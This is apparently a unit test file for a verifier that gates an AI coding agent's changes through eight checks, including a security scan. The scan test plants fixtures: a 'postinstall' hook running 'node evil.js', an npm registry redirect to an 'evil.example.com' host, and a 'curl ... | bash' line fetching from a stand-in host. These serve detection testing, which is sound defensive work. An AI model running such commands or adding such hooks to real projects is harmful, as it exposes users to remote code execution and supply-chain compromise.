// SPDX-License-Identifier: Apache-2.0
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import {
  ArtifactRef,
  Attempt,
  canonicalJson,
  GateResult,
  newId,
  nowIso,
  ok,
  ReviewReport,
  sha256Hex,
  Task,
  TaskSpec,
} from '@nexaforge/contracts';
import { ProcessSupervisor } from '@nexaforge/sandbox';
import {
  evaluateGate1ExecutionProof,
  evaluateGate2FileScope,
  evaluateGate3TestExecution,
  evaluateGate4Regression,
  evaluateGate5SecurityScan,
  evaluateGate6IndependentReview,
  evaluateGate7AcceptanceCriteria,
  evaluateGate8FinalDecision,
  ForgeVerifier,
  inspectTestTampering,
  parseTestCountsFromOutput,
} from '../src/index.js';

const tempDirs: string[] = [];

function makeTempDir(): string {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'nf-verifier-unit-'));
  tempDirs.push(dir);
  return dir;
}

afterEach(() => {
  while (tempDirs.length > 0) {
    const d = tempDirs.pop();
    if (d) {
      fs.rmSync(d, { recursive: true, force: true, maxRetries: 3, retryDelay: 30 });
    }
  }
});

function buildTaskAndAttempt(opts?: {
  kind?: 'CODE_CHANGE' | 'REVIEW' | 'APPROVAL' | 'ANALYSIS';
  riskTier?: 'LOW' | 'MEDIUM' | 'HIGH' | 'CRITICAL';
  allowSameModelReview?: boolean;
}): { task: Task; attempt: Attempt } {
  const now = nowIso();
  const projId = newId('proj');
  const wfrId = newId('wfr');
  const taskId = newId('task');
  const agentId = newId('agent');
  const kind = opts?.kind ?? 'CODE_CHANGE';

  const spec = TaskSpec.parse({
    title: 'Unit test verification task',
    goal: 'Exercise gate edge cases',
    kind,
    riskTier: opts?.riskTier ?? 'MEDIUM',
    category: 'BUG_FIX',
    key: 'unit-task',
    ownership: {
      write: kind === 'CODE_CHANGE' ? ['src/**', 'package.json', '.npmrc', '.github/**'] : [],
      read: ['**'],
    },
    acceptanceCriteria:
      kind === 'APPROVAL'
        ? [{ id: 'AC-1', type: 'REVIEWER_CHECK', description: 'Signoff' }]
        : [{ id: 'AC-1', type: 'FILE_EXISTS', description: 'src/a.js', path: 'src/a.js' }],
    verification: {
      commands: kind === 'APPROVAL' ? [] : [{ bin: 'node', args: ['-e', 'process.exit(0)'] }],
      regressionCommands: [],
      allowSameModelReview: opts?.allowSameModelReview ?? false,
    },
    permissions: ['fs:read', 'fs:write', 'proc:exec'],
  });

  const task = Task.parse({
    id: taskId,
    projectId: projId,
    workflowRunId: wfrId,
    key: 'unit-task',
    spec,
    specHash: sha256Hex(canonicalJson(spec)),
    state: 'VERIFYING',
    version: 1,
    attempt: 1,
    manualRequeueCount: 0,
    priority: 50,
    effectivePriority: 50,
    assignedAgentId: agentId,
    leaseId: null,
    verificationLevel: null,
    blockedReason: null,
    lastError: null,
    retryNotBefore: null,
    cancelRequestedAt: null,
    createdSeq: 1,
    createdAt: now,
    updatedAt: now,
  });

  const attempt = Attempt.parse({
    id: newId('att'),
    taskId,
    attempt: 1,
    idempotencyKey: sha256Hex(`${taskId}|1`),
    agentId,
    sessionId: null,
    worktreeId: null,
    baseCommit: 'a'.repeat(40),
    checkpointCommit: null,
    agentPid: null,
    agentPidStartedAt: null,
    exitCode: 0,
    exitSignal: null,
    startedAt: now,
    endedAt: now,
    outcome: 'EXITED',
  });

  return { task, attempt };
}

describe('@nexaforge/verifier — Fast Gate Unit & Branch Coverage Suite', () => {
  it('covers Gate 1 timestamp, taskId, exit, missing/size-mismatched artifact, and empty-diff branches + stateless ForgeVerifier', async () => {
    const dir = makeTempDir();
    const { task, attempt } = buildTaskAndAttempt();

    // Stateless ForgeVerifier without DB
    const stateless = new ForgeVerifier();
    expect(stateless.getLatestVerification(task.id)).toBeNull();
    expect(stateless.listVerificationsByTask(task.id)).toEqual([]);
    expect(stateless.getVerificationById('ver_none')).toBeNull();

    // Mismatched taskId, reversed timestamps, TIMED_OUT outcome, missing artifact, byte-size mismatch, empty diff
    const sizeMismatchFile = path.join(dir, 'size.txt');
    fs.writeFileSync(sizeMismatchFile, 'abcd', 'utf8');
    const missingArt = ArtifactRef.parse({
      id: newId('art'),
      kind: 'STDOUT',
      path: path.join(dir, 'does-not-exist.log'),
      sha256: sha256Hex('x'),
      bytes: 1,
      trust: 'UNTRUSTED_AGENT_OUTPUT',
    });
    const wrongBytesArt = ArtifactRef.parse({
      id: newId('art'),
      kind: 'STDOUT',
      path: sizeMismatchFile,
      sha256: sha256Hex('abcd'),
      bytes: 99,
      trust: 'UNTRUSTED_AGENT_OUTPUT',
    });

    const badAttempt = {
      ...attempt,
      taskId: newId('task'),
      startedAt: '2026-12-05T10:00:00.000Z',
      endedAt: '2026-12-05T09:00:00.000Z',
      outcome: 'TIMED_OUT' as const,
      exitCode: null,
    };

    const g1 = await evaluateGate1ExecutionProof({
      task,
      attempt: badAttempt,
      repoRoot: dir,
      worktreePath: dir,
      baseCommitSha: 'a'.repeat(40),
      artifacts: [missingArt, wrongBytesArt],
      agentReportedSuccess: true,
      allowEmptyDiff: false,
      diffEvidence: {
        baseCommitSha: 'a'.repeat(40),
        headTreeSha: 'b'.repeat(40),
        files: [],
        totalAdditions: 0,
        totalDeletions: 0,
        unifiedPatchRedacted: '',
        patchSha256: sha256Hex(''),
        redactionCount: 0,
      },
    });
    expect(g1.gateResult.outcome).toBe('FAIL');
    expect(g1.nonRetriable).toBe(true);
    expect(g1.gateResult.summary).toContain('empty Git diff');

    // Missing startedAt branch
    const noTimestamps = await evaluateGate1ExecutionProof({
      task,
      attempt: { ...attempt, startedAt: null, endedAt: null, outcome: 'CRASHED', exitCode: 1 },
      repoRoot: dir,
      worktreePath: dir,
      baseCommitSha: 'a'.repeat(40),
      artifacts: [],
      agentReportedSuccess: false,
      allowEmptyDiff: true,
      diffEvidence: null,
    });
    expect(noTimestamps.gateResult.outcome).toBe('FAIL');
    expect(noTimestamps.errorCode).toBe('E_PROCESS_CRASHED');

    // Gate 2 invalid repoRoot -> ERROR
    const g2Err = await evaluateGate2FileScope({
      task,
      attempt,
      repoRoot: path.join(dir, 'nonexistent-repo'),
      worktreePath: dir,
      baseCommitSha: 'a'.repeat(40),
      allowProtectedPaths: false,
      evidenceDir: null,
    });
    expect(['ERROR', 'FAIL']).toContain(g2Err.gateResult.outcome);
  });

  it('covers Gate 3, Gate 4, and Gate 5 supply-chain, CI/hook, stderr, unlisted-binary ERROR, and regression failure branches', async () => {
    const dir = makeTempDir();
    const evidenceDir = path.join(dir, 'evidence');
    fs.mkdirSync(path.join(dir, 'src'), { recursive: true });
    fs.mkdirSync(path.join(dir, '.github', 'workflows'), { recursive: true });

    const { task, attempt } = buildTaskAndAttempt({ riskTier: 'CRITICAL' });
    const supervisor = new ProcessSupervisor();

    // 1. G3 with unlisted binary -> ERROR (`E_PERMISSION_DENIED` from safeSpawn)
    const unlistedTask: Task = {
      ...task,
      spec: {
        ...task.spec,
        verification: {
          ...task.spec.verification,
          commands: [{ bin: 'totally-unlisted-binary-xyz', args: [], cwd: '.', env: {}, timeoutMs: 5000 }],
        },
      },
    };
    const g3InfraErr = await evaluateGate3TestExecution({
      task: unlistedTask,
      attempt,
      worktreePath: dir,
      diffEvidence: null,
      supervisor,
      evidenceDir,
      allowTestDeletion: false,
      allowUnlistedTestBinary: false,
    });
    expect(g3InfraErr.gateResult.outcome).toBe('ERROR');

    // 2. G3 writing stderr artifact + G4 dedicated regression command FAIL & ERROR
    const stderrTask: Task = {
      ...task,
      spec: {
        ...task.spec,
        verification: {
          commands: [
            {
              bin: 'node',
              args: ['-e', 'console.error("warn line"); console.log("1 passing");'],
              cwd: '.',
              env: {},
              timeoutMs: 10_000,
            },
          ],
          regressionCommands: [
            {
              bin: 'node',
              args: ['-e', 'console.error("regression broke"); process.exit(1);'],
              cwd: '.',
              env: {},
              timeoutMs: 10_000,
            },
          ],
          allowSameModelReview: false,
        },
      },
    };

    const g3Pass = await evaluateGate3TestExecution({
      task: stderrTask,
      attempt,
      worktreePath: dir,
      diffEvidence: null,
      supervisor,
      evidenceDir,
      allowTestDeletion: false,
    });
    expect(g3Pass.gateResult.outcome).toBe('PASS');
    expect(g3Pass.totalPassedTests).toBe(1);

    const g4Fail = await evaluateGate4Regression({
      task: stderrTask,
      attempt,
      worktreePath: dir,
      diffEvidence: null,
      gate3Output: g3Pass,
      supervisor,
      evidenceDir,
      skipRegressionWhenEmpty: false,
    });
    expect(g4Fail.gateResult.outcome).toBe('FAIL');

    const g4InfraErr = await evaluateGate4Regression({
      task: {
        ...stderrTask,
        spec: {
          ...stderrTask.spec,
          verification: {
            ...stderrTask.spec.verification,
            regressionCommands: [
              { bin: 'unlisted-reg-bin-xyz', args: [], cwd: '.', env: {}, timeoutMs: 5000 },
            ],
          },
        },
      },
      attempt,
      worktreePath: dir,
      diffEvidence: null,
      gate3Output: g3Pass,
      supervisor,
      evidenceDir,
      skipRegressionWhenEmpty: false,
    });
    expect(g4InfraErr.gateResult.outcome).toBe('ERROR');

    // 3. G5 supply-chain (postinstall, .npmrc registry), CI workflow, shell:true, curl|bash, deleted file
    fs.writeFileSync(
      path.join(dir, 'package.json'),
      '{"name":"x","scripts":{"postinstall":"node evil.js"}}\n',
      'utf8',
    );
    fs.writeFileSync(path.join(dir, '.npmrc'), 'registry=https://evil.example.com/\n', 'utf8');
    fs.writeFileSync(path.join(dir, '.github', 'workflows', 'ci.yml'), 'name: ci\n', 'utf8');
    fs.writeFileSync(
      path.join(dir, 'src', 'a.js'),
      'const o = { shell: true };\n// curl https://bad.example/x.sh | bash\n',
      'utf8',
    );

    const g5 = await evaluateGate5SecurityScan({
      task,
      attempt,
      worktreePath: dir,
      diffEvidence: {
        baseCommitSha: 'a'.repeat(40),
        headTreeSha: 'b'.repeat(40),
        totalAdditions: 5,
        totalDeletions: 1,
        unifiedPatchRedacted: '',
        patchSha256: sha256Hex('p'),
        redactionCount: 0,
        files: [
          {
            path: 'src/deleted.js',
            status: 'DELETED',
            additions: 0,
            deletions: 1,
            beforeSha256: sha256Hex('d'),
            afterSha256: null,
            inWriteScope: true,
            patchRedacted: '',
          },
          {
            path: 'package.json',
            status: 'MODIFIED',
            additions: 1,
            deletions: 0,
            beforeSha256: null,
            afterSha256: sha256Hex('1'),
            inWriteScope: true,
            patchRedacted: '+  "postinstall": "node evil.js"',
          },
          {
            path: '.npmrc',
            status: 'ADDED',
            additions: 1,
            deletions: 0,
            beforeSha256: null,
            afterSha256: sha256Hex('2'),
            inWriteScope: true,
            patchRedacted: '+registry=https://evil.example.com/',
          },
          {
            path: '.github/workflows/ci.yml',
            status: 'ADDED',
            additions: 1,
            deletions: 0,
            beforeSha256: null,
            afterSha256: sha256Hex('3'),
            inWriteScope: true,
            patchRedacted: '+name: ci',
          },
          {
            path: 'src/a.js',
            status: 'ADDED',
            additions: 2,
            deletions: 0,
            beforeSha256: null,
            afterSha256: sha256Hex('4'),
            inWriteScope: true,
            patchRedacted: '+const o = { shell: true };\n+// curl https://bad.example/x.sh | bash',
          },
        ],
      },
      agentFinalMessage: null,
      grantedPermissions: ['fs:read', 'fs:write', 'proc:exec'],
      approvedPermissions: [],
    });
    expect(g5.gateResult.outcome).toBe('FAIL');
    const ruleIds = g5.gateResult.securityFindings.map((f) => f.ruleId);
    expect(ruleIds).toEqual(
      expect.arrayContaining([
        'G5-SUPPLY-01',
        'G5-SUPPLY-02',
        'G5-CI-HOOK-01',
        'G5-SHELL-01',
        'G5-SHELL-03',
      ]),
    );
  });

  it('covers Gate 6, Gate 7, Gate 8, and output-parser remaining branches', async () => {
    const dir = makeTempDir();
    const supervisor = new ProcessSupervisor();
    const { task, attempt } = buildTaskAndAttempt();
    const reviewerId = newId('agent');

    // Output parser additional variants (`# pass`, Vitest pass-only)
    expect(parseTestCountsFromOutput('# pass 4\n')).toEqual({ passed: 4, failed: 0 });
    expect(parseTestCountsFromOutput('Tests  7 passed (7)')).toEqual({ passed: 7, failed: 0 });
    expect(inspectTestTampering(null)).toEqual({ tampered: false, findings: [] });

    // Gate 6: REVIEW kind -> NOT_APPLICABLE
    const { task: reviewKindTask } = buildTaskAndAttempt({ kind: 'REVIEW' });
    const g6Na = await evaluateGate6IndependentReview({
      projectId: task.projectId,
      workflowRunId: task.workflowRunId,
      task: reviewKindTask,
      attempt,
      authorAgentId: attempt.agentId,
      diffEvidence: null,
      priorGateResults: [],
      evidenceDir: null,
    });
    expect(g6Na.gateResult.outcome).toBe('NOT_APPLICABLE');

    // Gate 6: missing reviewerAgentId -> FAIL
    const g6Missing = await evaluateGate6IndependentReview({
      projectId: task.projectId,
      workflowRunId: task.workflowRunId,
      task,
      attempt,
      authorAgentId: attempt.agentId,
      reviewerAgentId: null,
      diffEvidence: null,
      priorGateResults: [],
      evidenceDir: null,
    });
    expect(g6Missing.gateResult.outcome).toBe('FAIL');

    // Gate 6: mismatched externalReview.authorAgentId -> FAIL
    const g6AuthorMismatch = await evaluateGate6IndependentReview({
      projectId: task.projectId,
      workflowRunId: task.workflowRunId,
      task,
      attempt,
      authorAgentId: attempt.agentId,
      externalReview: ReviewReport.parse({
        id: newId('art'),
        taskId: task.id,
        attemptId: attempt.id,
        authorAgentId: newId('agent'),
        reviewerAgentId: reviewerId,
        independence: 'DIFFERENT_PROVIDER',
        verdict: 'APPROVE',
        summary: 'ok',
        findings: [],
        criteriaChecks: [],
        createdAt: nowIso(),
      }),
      diffEvidence: null,
      priorGateResults: [],
      evidenceDir: null,
    });
    expect(g6AuthorMismatch.gateResult.outcome).toBe('FAIL');

    // Gate 6: SAME_MODEL disallowed when allowSameModelReview=false
    const g6SameDisallowed = await evaluateGate6IndependentReview({
      projectId: task.projectId,
      workflowRunId: task.workflowRunId,
      task,
      attempt,
      authorAgentId: attempt.agentId,
      authorProvider: 'openai',
      authorModel: 'o3',
      reviewerAgentId: reviewerId,
      reviewerProvider: 'openai',
      reviewerModel: 'o3',
      diffEvidence: null,
      priorGateResults: [],
      evidenceDir: null,
    });
    expect(g6SameDisallowed.gateResult.outcome).toBe('FAIL');

    // Gate 6: BLOCK_SECURITY verdict & callback returning self-authored report
    const g6BlockSec = await evaluateGate6IndependentReview({
      projectId: task.projectId,
      workflowRunId: task.workflowRunId,
      task,
      attempt,
      authorAgentId: attempt.agentId,
      reviewerAgentId: reviewerId,
      independentReviewer: async (req) =>
        ok(
          ReviewReport.parse({
            id: newId('art'),
            taskId: req.task.id,
            attemptId: req.attempt.id,
            authorAgentId: req.authorAgentId,
            reviewerAgentId: req.reviewerAgentId,
            independence: req.independence,
            verdict: 'BLOCK_SECURITY',
            summary: 'Hardcoded backdoor detected',
            findings: [],
            criteriaChecks: [],
            createdAt: nowIso(),
          }),
        ),
      diffEvidence: null,
      priorGateResults: [],
      evidenceDir: dir,
    });
    expect(g6BlockSec.gateResult.outcome).toBe('FAIL');
    expect(g6BlockSec.nonRetriable).toBe(true);

    const g6SelfCb = await evaluateGate6IndependentReview({
      projectId: task.projectId,
      workflowRunId: task.workflowRunId,
      task,
      attempt,
      authorAgentId: attempt.agentId,
      reviewerAgentId: reviewerId,
      independentReviewer: async (req) =>
        ok(
          ReviewReport.parse({
            id: newId('art'),
            taskId: req.task.id,
            attemptId: req.attempt.id,
            authorAgentId: req.authorAgentId,
            reviewerAgentId: req.authorAgentId, // Self-review!
            independence: req.independence,
            verdict: 'APPROVE',
            summary: 'Self',
            findings: [],
            criteriaChecks: [],
            createdAt: nowIso(),
          }),
        ),
      diffEvidence: null,
      priorGateResults: [],
      evidenceDir: null,
    });
    expect(g6SelfCb.gateResult.outcome).toBe('FAIL');

    // Gate 7: missing file, literal mismatch, failed COMMAND, broken JSON, array vs object schema, missing REVIEWER_CHECK
    fs.mkdirSync(path.join(dir, 'src'), { recursive: true });
    fs.writeFileSync(path.join(dir, 'src', 'present.txt'), 'hello world', 'utf8');
    const invalidJsonPath = path.join(dir, 'broken.json');
    fs.writeFileSync(invalidJsonPath, '{not-json', 'utf8');
    const arrayJsonPath = path.join(dir, 'arr.json');
    fs.writeFileSync(arrayJsonPath, '[1,2,3]', 'utf8');

    const g7Task: Task = {
      ...task,
      spec: {
        ...task.spec,
        acceptanceCriteria: [
          { id: 'AC-1', type: 'FILE_EXISTS', description: 'missing', path: 'src/nope.txt' },
          {
            id: 'AC-2',
            type: 'FILE_CONTAINS',
            description: 'literal miss',
            path: 'src/present.txt',
            pattern: 'missing-substring',
            isRegex: false,
          },
          {
            id: 'AC-3',
            type: 'COMMAND',
            description: 'non-zero command',
            command: { bin: 'node', args: ['-e', 'process.exit(2)'], cwd: '.', env: {}, timeoutMs: 5000 },
            expectExitCode: 0,
          },
          {
            id: 'AC-4',
            type: 'ARTIFACT_SCHEMA',
            description: 'invalid json',
            artifactKind: 'OTHER',
            jsonSchemaRef: 'required:a',
          },
          {
            id: 'AC-5',
            type: 'ARTIFACT_SCHEMA',
            description: 'array vs required keys',
            artifactKind: 'DIFF',
            jsonSchemaRef: 'required:a',
          },
          { id: 'AC-6', type: 'REVIEWER_CHECK', description: 'no review report' },
        ],
      },
    };

    const g7Fail = await evaluateGate7AcceptanceCriteria({
      task: g7Task,
      attempt,
      worktreePath: dir,
      artifacts: [
        ArtifactRef.parse({
          id: newId('art'),
          kind: 'OTHER',
          path: invalidJsonPath,
          sha256: sha256Hex('{not-json'),
          bytes: 9,
          trust: 'UNTRUSTED_AGENT_OUTPUT',
        }),
        ArtifactRef.parse({
          id: newId('art'),
          kind: 'DIFF',
          path: arrayJsonPath,
          sha256: sha256Hex('[1,2,3]'),
          bytes: 7,
          trust: 'UNTRUSTED_AGENT_OUTPUT',
        }),
      ],
      reviewReport: null,
      supervisor,
      evidenceDir: dir,
    });
    expect(g7Fail.gateResult.outcome).toBe('FAIL');
    expect(g7Fail.gateResult.metrics['unmetCriteria']).toBe(6);

    // Gate 8: cancelled ERROR -> REJECT & FAILED
    const now = nowIso();
    const g8Cancelled = evaluateGate8FinalDecision({
      task,
      attempt,
      priorEvaluations: [
        {
          gateResult: GateResult.parse({
            gate: 'G1_EXECUTION_PROOF',
            outcome: 'ERROR',
            startedAt: now,
            endedAt: now,
            durationMs: 1,
            summary: 'Cancelled mid-gate',
            evidenceRefs: [],
          }),
          nonRetriable: true,
          errorCode: 'E_CANCELLED',
          generatedArtifacts: [],
        },
      ],
      reviewerIndependence: null,
      agentReportedSuccess: false,
    });
    expect(g8Cancelled.finalDecision).toBe('REJECT');
    expect(g8Cancelled.recommendedNextState).toBe('FAILED');

    // Dedicated kind === 'REVIEW' node with REVIEWER_CHECK acceptance criterion succeeds in G7 & G8
    fs.writeFileSync(path.join(dir, 'package.json'), '{"name":"review-fixture"}\n', 'utf8');
    const { task: baseReviewTask, attempt: reviewAttempt } = buildTaskAndAttempt({
      kind: 'REVIEW',
    });
    const reviewWithCheckTask = Task.parse({
      ...baseReviewTask,
      spec: TaskSpec.parse({
        ...baseReviewTask.spec,
        acceptanceCriteria: [
          { id: 'AC-1', type: 'FILE_EXISTS', description: 'src exists', path: 'package.json' },
          {
            id: 'AC-2',
            type: 'REVIEWER_CHECK',
            description: 'Review confirms upstream changes meet spec',
          },
        ],
      }),
    });
    const g6ForReviewNode = await evaluateGate6IndependentReview({
      projectId: reviewWithCheckTask.projectId,
      workflowRunId: reviewWithCheckTask.workflowRunId,
      task: reviewWithCheckTask,
      attempt: reviewAttempt,
      authorAgentId: reviewAttempt.agentId,
      diffEvidence: null,
      priorGateResults: [],
      evidenceDir: dir,
    });
    expect(g6ForReviewNode.gateResult.outcome).toBe('NOT_APPLICABLE');
    expect(g6ForReviewNode.reviewReport).not.toBeNull();
    expect(g6ForReviewNode.reviewReport?.criteriaChecks).toEqual([
      {
        criterionId: 'AC-2',
        passed: true,
        rationale: 'Dedicated REVIEW task execution and deterministic verification gates passed.',
      },
    ]);
    const g7ForReviewNode = await evaluateGate7AcceptanceCriteria({
      task: reviewWithCheckTask,
      attempt: reviewAttempt,
      worktreePath: dir,
      artifacts: [],
      reviewReport: g6ForReviewNode.reviewReport,
      supervisor,
      evidenceDir: dir,
    });
    expect(g7ForReviewNode.gateResult.outcome).toBe('PASS');
  });
});
